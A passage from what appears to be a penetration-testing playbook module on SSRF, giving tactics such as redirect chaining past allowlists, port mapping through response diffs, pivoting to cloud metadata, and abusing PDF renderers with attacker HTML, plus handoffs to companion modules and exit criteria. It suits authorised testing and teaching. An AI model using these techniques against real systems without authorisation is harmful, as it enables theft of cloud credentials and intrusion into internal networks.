3. Test IPv6 and mixed-notation addresses, and observe client differences (curl, Java, Node, Go): one URL
   can be safe in one component and dangerous in another.
4. Redirects are leverage. Control the initial allowlisted host and the next hop; the second hop usually
   has no validator.
5. Use tiny payloads and tight timeouts to map ports, keeping each sample's body identical. When
   responses are masked, diff length, ETag, status, and TLS error class.
6. Chain quickly to durable impact (a short-lived token, a harmless internal read) and stop there. After
   confirming SSRF, pivot immediately to cloud metadata; the walk is `cloud-credential-path`.
7. Treat PDF and report generation (wkhtmltopdf, headless Chrome, WeasyPrint) as SSRF surfaces with
   script execution: an iframe to the metadata endpoint inside attacker HTML is the whole chain. WebRTC
   TURN/STUN relays (`XOR-PEER-ADDRESS`) and Windows UNC paths are the same class on other transports.
8. SaaS tools ingested into internal networks (Sentry, Datadog, log forwarders) fetch internal addresses
   server-side: audit the tool, not only the application. One endpoint is not the class; four endpoints in
   one write-up became nine more when the API collection was filtered.

## Boundary and handoff

| Question | Owner |
|---|---|
| Which metadata path exists, how a read becomes a token, how the role walks | `cloud-credential-path` |
| Single-variable differential design across two parsers | `parser-differential-kit` |
| Multi-hop trust model from a cloud identity to cluster or account control | `cloud-identity-chain` |
| Kubernetes exposure after a credential is in hand | `kubernetes-misconfiguration` |
| Alternate data channels for a blind fetch | `blind-evidence-and-exfil` |

This file keeps the primitive and the immediate chain; do not duplicate the credential walk, the
provider token flow, or the role enumeration here.

## Exit criteria and summary

- A server-side request is proven or disproven with a stored exchange and a control.
- The defense is named, and either bypassed with one variable or recorded as a clean pass.
- Internal reachability is named by address and port, with what answered.
- One bounded impact read exists, or a blocked verdict with the reopen condition.
- Baseline, proof, and negative control are bound to the finding, and the endpoint is pinned.

Any feature that fetches remote content for a user is a potential tunnel into internal networks and
control planes. Bind scheme, host, port, headers, method, and redirect behavior explicitly, or expect an
attacker to route through them. A fetch with no body is still a finding if the collaborator saw it; a
fetch with a body is only critical when the body is a credential.
